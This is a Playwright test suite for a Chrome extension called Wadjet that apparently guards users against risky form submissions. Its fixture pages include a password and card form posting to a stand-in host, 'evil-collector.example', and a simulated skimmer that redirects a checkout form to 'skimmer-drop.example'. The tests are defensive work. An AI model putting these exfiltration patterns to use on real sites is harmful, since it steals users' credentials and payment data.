import { test, expect, chromium, type BrowserContext, type Worker } from '@playwright/test';
import http from 'node:http';
import { existsSync, mkdtempSync, readdirSync, rmSync } from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = dirname(__filename);
const DIST_DIR = resolve(__dirname, '..', 'dist');

function resolveChromiumExecutable(): string | undefined {
  const defaultPath = chromium.executablePath();
  if (defaultPath && existsSync(defaultPath)) {
    return defaultPath;
  }
  if (
    process.env.PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH &&
    existsSync(process.env.PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH)
  ) {
    return process.env.PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH;
  }
  const cacheDirs = [
    process.env.LOCALAPPDATA ? join(process.env.LOCALAPPDATA, 'ms-playwright') : '',
    join(homedir(), '.cache', 'ms-playwright'),
  ].filter(Boolean);

  for (const dir of cacheDirs) {
    if (!existsSync(dir)) continue;
    const entries = readdirSync(dir)
      .filter((name) => name.startsWith('chromium-'))
      .sort()
      .reverse();
    for (const entry of entries) {
      const candidates = [
        join(dir, entry, 'chrome-win64', 'chrome.exe'),
        join(dir, entry, 'chrome-win', 'chrome.exe'),
        join(dir, entry, 'chrome-linux', 'chrome'),
      ];
      for (const c of candidates) {
        if (existsSync(c)) return c;
      }
    }
  }
  return undefined;
}

function createFixtureServer(): Promise<{ server: http.Server; baseUrl: string }> {
  return new Promise((resolvePromise) => {
    const server = http.createServer((req, res) => {
      const reqUrl = new URL(req.url ?? '/', 'http://127.0.0.1');

      if (reqUrl.pathname === '/clean') {
        res.writeHead(200, {
          'Content-Type': 'text/html; charset=utf-8',
          'Strict-Transport-Security': 'max-age=31536000; includeSubDomains',
          'Content-Security-Policy': "default-src 'self'",
          'X-Frame-Options': 'DENY',
          'X-Content-Type-Options': 'nosniff',
          'Referrer-Policy': 'strict-origin-when-cross-origin',
          'Permissions-Policy': 'camera=(), microphone=()',
        });
        res.end(`<!doctype html>
          <html><head><title>Clean Site</title></head>
          <body>
            <h1>Clean Test Site</h1>
            <a href="/privacy-policy">Privacy Policy</a>
            <a href="/do-not-sell">Do Not Sell My Personal Information</a>
          </body></html>`);
        return;
      }

      if (reqUrl.pathname === '/risky-form') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html><head><title>Risky Checkout</title></head>
          <body>
            <h1>Checkout Test</h1>
            <form id="login-form" action="http://evil-collector.example/steal" method="POST">
              <input id="pw" type="password" name="password" autocomplete="current-password" />
              <input id="cc" type="text" name="card_number" autocomplete="cc-number" />
              <button id="submit-btn" type="submit">Submit Credentials</button>
            </form>
            <iframe src="https://js.stripe.com/v3/elements-inner-card.html"></iframe>
            <script>
              document.cookie = "_ga=GA1.1.123456789; path=/";
              document.cookie = "theme=dark; path=/";
            </script>
          </body></html>`);
        return;
      }

      if (reqUrl.pathname === '/dynamic-mutate') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html><head><title>Dynamic Hijack Test</title></head>
          <body>
            <form id="checkout-form" action="/local-pay" method="POST">
              <input id="card" type="text" autocomplete="cc-number" name="cc" />
              <button id="pay-btn" type="submit">Pay Now</button>
            </form>
          </body></html>`);
        return;
      }

      if (reqUrl.pathname === '/spa') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html><head><title>SPA App</title></head>
          <body>
            <div id="app">Home View</div>
            <button id="go-login" type="button">Go to Login</button>
            <script>
              document.getElementById('go-login').addEventListener('click', () => {
                history.pushState({}, '', '/spa/login');
                document.getElementById('app').innerHTML =
                  '<form id="spa-form" action="/spa/auth" method="POST"><input type="password" name="pwd" /></form>';
              });
            </script>
          </body></html>`);
        return;
      }

      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end('<!doctype html><html><body>OK</body></html>');
    });

    server.listen(0, '127.0.0.1', () => {
      const addr = server.address();
      const port = typeof addr === 'object' && addr ? addr.port : 0;
      resolvePromise({ server, baseUrl: `http://127.0.0.1:${port}` });
    });
  });
}

async function getServiceWorker(context: BrowserContext): Promise<Worker> {
  const existing = context.serviceWorkers();
  if (existing.length > 0 && existing[0]) {
    return existing[0];
  }
  return await context.waitForEvent('serviceworker', { timeout: 15_000 });
}

test.describe('Wadjet Chrome MV3 Browser E2E Suite', () => {
  let server: http.Server;
  let baseUrl: string;
  let userDataDir: string;
  let context: BrowserContext;
  let extensionId: string;
  const externalRequests: string[] = [];

  test.beforeAll(async () => {
    const started = await createFixtureServer();
    server = started.server;
    baseUrl = started.baseUrl;
    userDataDir = mkdtempSync(join(tmpdir(), 'wadjet-e2e-'));

    context = await chromium.launchPersistentContext(userDataDir, {
      executablePath: resolveChromiumExecutable(),
      headless: false,
      ignoreDefaultArgs: ['--disable-extensions'],
      args: [
        '--headless=new',
        `--disable-extensions-except=${DIST_DIR}`,
        `--load-extension=${DIST_DIR}`,
      ],
    });

    context.on('request', (req) => {
      const url = req.url();
      if (
        (url.startsWith('http://') || url.startsWith('https://')) &&
        !url.startsWith('http://127.0.0.1') &&
        !url.startsWith('http://localhost') &&
        !url.startsWith('https://js.stripe.com')
      ) {
        externalRequests.push(url);
      }
    });

    const sw = await getServiceWorker(context);
    extensionId = new URL(sw.url()).host;
  });

  test.afterAll(async () => {
    await context?.close();
    await new Promise<void>((resolveClose) => server?.close(() => resolveClose()));
    if (userDataDir) {
      rmSync(userDataDir, { recursive: true, force: true });
    }
  });

  test('loads Chrome MV3 extension with active service worker and renders Popup, Report, Privacy Dashboard & Settings with zero console/CSP errors', async () => {
    expect(extensionId).toMatch(/^[a-z]{32}$/);

    // Navigate a tab to clean fixture page
    const sitePage = await context.newPage();
    await sitePage.goto(`${baseUrl}/clean`, { waitUntil: 'networkidle' });
    await sitePage.waitForTimeout(800);

    // Get tabId of clean site via service worker
    const sw = await getServiceWorker(context);
    const cleanTabId = await sw.evaluate(async (targetUrl) => {
      const tabs = await chrome.tabs.query({ url: `${targetUrl}*` });
      return tabs[0]?.id;
    }, `${baseUrl}/clean`);
    expect(cleanTabId).toBeDefined();

    // Open Popup and verify zero console errors and live rendering
    const popupPage = await context.newPage();
    const popupErrors: string[] = [];
    popupPage.on('pageerror', (err) => popupErrors.push(err.message));
    popupPage.on('console', (msg) => {
      if (msg.type() === 'error') popupErrors.push(msg.text());
    });

    await popupPage.goto(`chrome-extension://${extensionId}/popup.html`);
    await expect(popupPage.getByRole('heading', { name: 'Wadjet' })).toBeVisible();
    await expect(popupPage.getByText('Know before you share.')).toBeVisible();
    expect(popupErrors).toHaveLength(0);

    // Open Detailed Security Report for the clean tab
    const reportPage = await context.newPage();
    const reportErrors: string[] = [];
    reportPage.on('pageerror', (err) => reportErrors.push(err.message));
    await reportPage.goto(
      `chrome-extension://${extensionId}/report.html?view=report&tabId=${cleanTabId}`
    );
    await expect(
      reportPage.getByRole('heading', { name: 'Overall Risk Assessment' })
    ).toBeVisible();
    await expect(reportPage.getByText('Scan Coverage & Module Status')).toBeVisible();

    // Switch to Privacy Dashboard and verify DNR status & Privacy Policy detection
    await reportPage.getByRole('button', { name: 'Privacy Dashboard', exact: true }).click();
    await expect(reportPage.getByText(/Declarative Tracker Blocking/i)).toBeVisible();
    await expect(reportPage.getByText('Privacy Policy: Detected')).toBeVisible();
    expect(reportErrors).toHaveLength(0);

    // Verify Security Warning page renders cleanly with zero console/CSP errors
    const warningPage = await context.newPage();
    const warningErrors: string[] = [];
    warningPage.on('pageerror', (err) => warningErrors.push(err.message));
    warningPage.on('console', (msg) => {
      if (msg.type() === 'error') warningErrors.push(msg.text());
    });
    await warningPage.goto(`chrome-extension://${extensionId}/warning.html`);
    await expect(
      warningPage.getByRole('heading', { name: 'Security Warning Expired' })
    ).toBeVisible();
    expect(warningErrors).toHaveLength(0);
    await warningPage.close();

    // Open Settings (options.html), verify Local-Only Mode, toggle DNR, and Clear Temporary Data
    const optionsPage = await context.newPage();
    const optionsErrors: string[] = [];
    optionsPage.on('pageerror', (err) => optionsErrors.push(err.message));
    await optionsPage.goto(`chrome-extension://${extensionId}/options.html`);
    await expect(optionsPage.getByText('Local-Only Privacy Mode')).toBeVisible();
    await expect(optionsPage.getByText('Active · Zero Outbound Requests')).toBeVisible();
    await expect(optionsPage.getByText('Security & MV3 Limitations')).toBeVisible();

    // Toggle DNR ON then back OFF and verify Chrome's authoritative getEnabledRulesets()
    const dnrSwitch = optionsPage.getByRole('switch', {
      name: /Block known third-party trackers/i,
    });
    await expect(dnrSwitch).toHaveAttribute('aria-checked', 'false');
    await dnrSwitch.click();
    await expect(dnrSwitch).toHaveAttribute('aria-checked', 'true');
    const enabledAfterOn = await sw.evaluate(() =>
      chrome.declarativeNetRequest.getEnabledRulesets()
    );
    expect(enabledAfterOn).toContain('wadjet_tracker_protection_v1');

    await dnrSwitch.click();
    await expect(dnrSwitch).toHaveAttribute('aria-checked', 'false');
    const enabledAfterOff = await sw.evaluate(() =>
      chrome.declarativeNetRequest.getEnabledRulesets()
    );
    expect(enabledAfterOff).not.toContain('wadjet_tracker_protection_v1');

    // Click Clear Temporary Data
    await optionsPage.getByRole('button', { name: 'Clear Temporary Data' }).click();
    await expect(optionsPage.getByText(/Temporary in-memory data cleared/i)).toBeVisible();
    expect(optionsErrors).toHaveLength(0);

    await popupPage.close();
    await reportPage.close();
    await optionsPage.close();
    await sitePage.close();
  });

  test('pauses risky form submission in an isolated closed Shadow DOM dialog (normal submit & requestSubmit) and detects dynamic action hijacking', async () => {
    const page = await context.newPage();
    await page.goto(`${baseUrl}/risky-form`, { waitUntil: 'networkidle' });
    await page.locator('#submit-btn').waitFor({ state: 'visible' });

    // Type sensitive test values (Wadjet must NEVER read these)
    await page.fill('#pw', 'MyTestPassword!123');
    await page.fill('#cc', '4111111111111111');

    // 1. Trigger normal button submit -> must be paused by closed Shadow DOM dialog
    await page.click('#submit-btn');
    await page.waitForFunction(() =>
      Array.from(document.documentElement.children).some(
        (el) => el.tagName === 'DIV' && (el as HTMLElement).style.zIndex === '2147483647'
      )
    );

    // Page MUST remain on /risky-form (did not navigate to evil-collector.example)
    expect(page.url()).toContain('/risky-form');

    // Shadow host must exist with CLOSED shadowRoot and NO predictable static ID or data attribute
    const guardInfo = await page.evaluate(() => {
      const host = Array.from(document.documentElement.children).find(
        (el) => el.tagName === 'DIV' && (el as HTMLElement).style.zIndex === '2147483647'
      );
      return {
        exists: Boolean(host),
        shadowRootAccessible: host ? host.shadowRoot !== null : null,
        hasStaticLegacyId: Boolean(document.getElementById('wadjet-submit-guard-host')),
        hasStaticDataAttr: Boolean(document.querySelector('[data-wadjet-guard="true"]')),
      };
    });
    expect(guardInfo.exists).toBe(true);
    expect(guardInfo.shadowRootAccessible).toBe(false);
    expect(guardInfo.hasStaticLegacyId).toBe(false);
    expect(guardInfo.hasStaticDataAttr).toBe(false);

    // Pressing Escape safely cancels the dialog
    await page.keyboard.press('Escape');
    await page.waitForFunction(
      () =>
        !Array.from(document.documentElement.children).some(
          (el) => el.tagName === 'DIV' && (el as HTMLElement).style.zIndex === '2147483647'
        )
    );
    const guardGoneAfterEsc = await page.evaluate(
      () =>
        !Array.from(document.documentElement.children).some(
          (el) => el.tagName === 'DIV' && (el as HTMLElement).style.zIndex === '2147483647'
        )
    );
    expect(guardGoneAfterEsc).toBe(true);

    // 2. Trigger programmatic requestSubmit() -> must ALSO be paused!
    await page.evaluate(() => {
      const form = document.getElementById('login-form') as HTMLFormElement;
      form.requestSubmit();
    });
    await page.waitForFunction(() =>
      Array.from(document.documentElement.children).some(
        (el) => el.tagName === 'DIV' && (el as HTMLElement).style.zIndex === '2147483647'
      )
    );
    const guardShownOnRequestSubmit = await page.evaluate(() =>
      Array.from(document.documentElement.children).some(
        (el) => el.tagName === 'DIV' && (el as HTMLElement).style.zIndex === '2147483647'
      )
    );
    expect(guardShownOnRequestSubmit).toBe(true);
    await page.keyboard.press('Escape');

    // Verify scan report captured password, payment card, Stripe iframe, and cookie names ONLY (no values!)
    const sw = await getServiceWorker(context);
    const tabId = await sw.evaluate(async (u) => {
      const tabs = await chrome.tabs.query({ url: `${u}*` });
      return tabs[0]?.id;
    }, `${baseUrl}/risky-form`);

    const reportPage = await context.newPage();
    await reportPage.goto(
      `chrome-extension://${extensionId}/report.html?view=report&tabId=${tabId}`
    );
    await expect(
      reportPage.getByRole('heading', {
        name: 'Password or payment form submits over unencrypted HTTP',
      })
    ).toBeVisible();
    // Privacy proof: neither password nor card number appears anywhere in the rendered UI!
    const reportText = await reportPage.locator('body').innerText();
    expect(reportText).not.toContain('MyTestPassword!123');
    expect(reportText).not.toContain('4111111111111111');
    expect(reportText).not.toContain('GA1.1.123456789');

    await reportPage.close();
    await page.close();

    // 3. Test dynamic post-load form action hijacking
    const dynPage = await context.newPage();
    await dynPage.goto(`${baseUrl}/dynamic-mutate`, { waitUntil: 'networkidle' });
    await dynPage.waitForTimeout(600);

    // Hostile post-load skimmer mutates action to external attacker
    await dynPage.evaluate(() => {
      const form = document.getElementById('checkout-form') as HTMLFormElement;
      form.setAttribute('action', 'https://skimmer-drop.example/collect');
    });
    await dynPage.waitForTimeout(1000);

    await dynPage.click('#pay-btn');
    await dynPage.waitForTimeout(300);
    expect(dynPage.url()).toContain('/dynamic-mutate');
    const mutatedGuardShown = await dynPage.evaluate(() =>
      Array.from(document.documentElement.children).some(
        (el) => el.tagName === 'DIV' && (el as HTMLElement).style.zIndex === '2147483647'
      )
    );
    expect(mutatedGuardShown).toBe(true);
    await dynPage.keyboard.press('Escape');
    await dynPage.close();
  });

  test('tracks SPA navigation and isolates concurrent tabs cleanly while making zero external requests in local-only mode', async () => {
    const tabA = await context.newPage();
    const tabB = await context.newPage();

    await tabA.goto(`${baseUrl}/clean`, { waitUntil: 'networkidle' });
    await tabB.goto(`${baseUrl}/spa`, { waitUntil: 'networkidle' });
    await tabB.waitForTimeout(700);

    // Trigger SPA route transition on Tab B introducing a password form
    await tabB.click('#go-login');
    await tabB.waitForTimeout(1200);
    expect(tabB.url()).toContain('/spa/login');

    const sw = await getServiceWorker(context);
    const { tabAId, tabBId } = await sw.evaluate(async (base) => {
      const a = await chrome.tabs.query({ url: `${base}/clean*` });
      const b = await chrome.tabs.query({ url: `${base}/spa/login*` });
      return { tabAId: a[0]?.id, tabBId: b[0]?.id };
    }, baseUrl);

    expect(tabAId).toBeDefined();
    expect(tabBId).toBeDefined();
    expect(tabAId).not.toBe(tabBId);

    // Verify Tab B report reflects SPA password form while Tab A has no forms
    const repB = await context.newPage();
    await repB.goto(`chrome-extension://${extensionId}/report.html?view=report&tabId=${tabBId}`);
    await expect(repB.getByText('spa-form')).toBeVisible();

    const repA = await context.newPage();
    await repA.goto(`chrome-extension://${extensionId}/report.html?view=report&tabId=${tabAId}`);
    await expect(
      repA.getByText('No HTML forms or standalone sensitive input fields were detected')
    ).toBeVisible();

    // Verify ZERO unauthorized external network requests occurred in local-only mode
    expect(externalRequests).toHaveLength(0);

    await repA.close();
    await repB.close();
    await tabA.close();
    await tabB.close();
  });

  test('verifies zero browsing history in chrome.storage.local, volatile session cleanup on tab close, and offline local-only resilience', async () => {
    const sw = await getServiceWorker(context);

    // Open a tab, let Wadjet scan it, then close it
    const tempPage = await context.newPage();
    await tempPage.goto(`${baseUrl}/clean`, { waitUntil: 'networkidle' });
    await tempPage.waitForTimeout(700);

    const tabId = await sw.evaluate(async (u) => {
      const tabs = await chrome.tabs.query({ url: `${u}*` });
      return tabs[0]?.id;
    }, `${baseUrl}/clean`);
    expect(tabId).toBeDefined();

    // Close the tab and wait briefly for tabs.onRemoved cleanup
    await tempPage.close();
    await new Promise((r) => setTimeout(r, 400));

    // Verify chrome.storage.session purged the closed tab's volatile key AND chrome.storage.local has ZERO browsing history
    const storageAudit = await sw.evaluate(async (closedTabId) => {
      const localAll = await chrome.storage.local.get(null);
      const sessionAll = await chrome.storage.session.get(null);
      return {
        localKeys: Object.keys(localAll),
        localJson: JSON.stringify(localAll),
        hasClosedTabInSession: Object.prototype.hasOwnProperty.call(
          sessionAll,
          `wadjet_session_v1:tab:${closedTabId}`
        ),
      };
    }, tabId);

    expect(storageAudit.hasClosedTabInSession).toBe(false);
    expect(storageAudit.localKeys.every((k) => k === 'wadjet_user_settings_v1')).toBe(true);
    expect(storageAudit.localJson).not.toContain('127.0.0.1');
    expect(storageAudit.localJson).not.toContain('/clean');
    expect(storageAudit.localJson).not.toContain('/risky-form');

    // Verify navigating away from a scanned web page to about:blank immediately purges volatile session state
    const navPage = await context.newPage();
    await navPage.goto(`${baseUrl}/clean`, { waitUntil: 'networkidle' });
    await navPage.waitForTimeout(700);
    const navTabId = await sw.evaluate(async (u) => {
      const tabs = await chrome.tabs.query({ url: `${u}*` });
      return tabs[0]?.id;
    }, `${baseUrl}/clean`);
    expect(navTabId).toBeDefined();

    await navPage.goto('about:blank');
    await navPage.waitForTimeout(400);
    const hasAfterBlank = await sw.evaluate(async (id) => {
      const sessionAll = await chrome.storage.session.get(null);
      return Object.prototype.hasOwnProperty.call(sessionAll, `wadjet_session_v1:tab:${id}`);
    }, navTabId);
    expect(hasAfterBlank).toBe(false);
    await navPage.close();

    // Verify MV3 service-worker CSP blocks plaintext http:// fetch (connect-src 'self' https:)
    const httpFetchBlocked = await sw.evaluate(async (url) => {
      try {
        await fetch(url);
        return false;
      } catch {
        return true;
      }
    }, `${baseUrl}/clean`);
    expect(httpFetchBlocked).toBe(true);

    // Verify popup & settings operate cleanly offline
    await context.setOffline(true);
    const offlineOptions = await context.newPage();
    await offlineOptions.goto(`chrome-extension://${extensionId}/options.html`);
    await expect(offlineOptions.getByText('Local-Only Privacy Mode')).toBeVisible();
    await offlineOptions.close();
    await context.setOffline(false);
  });
});
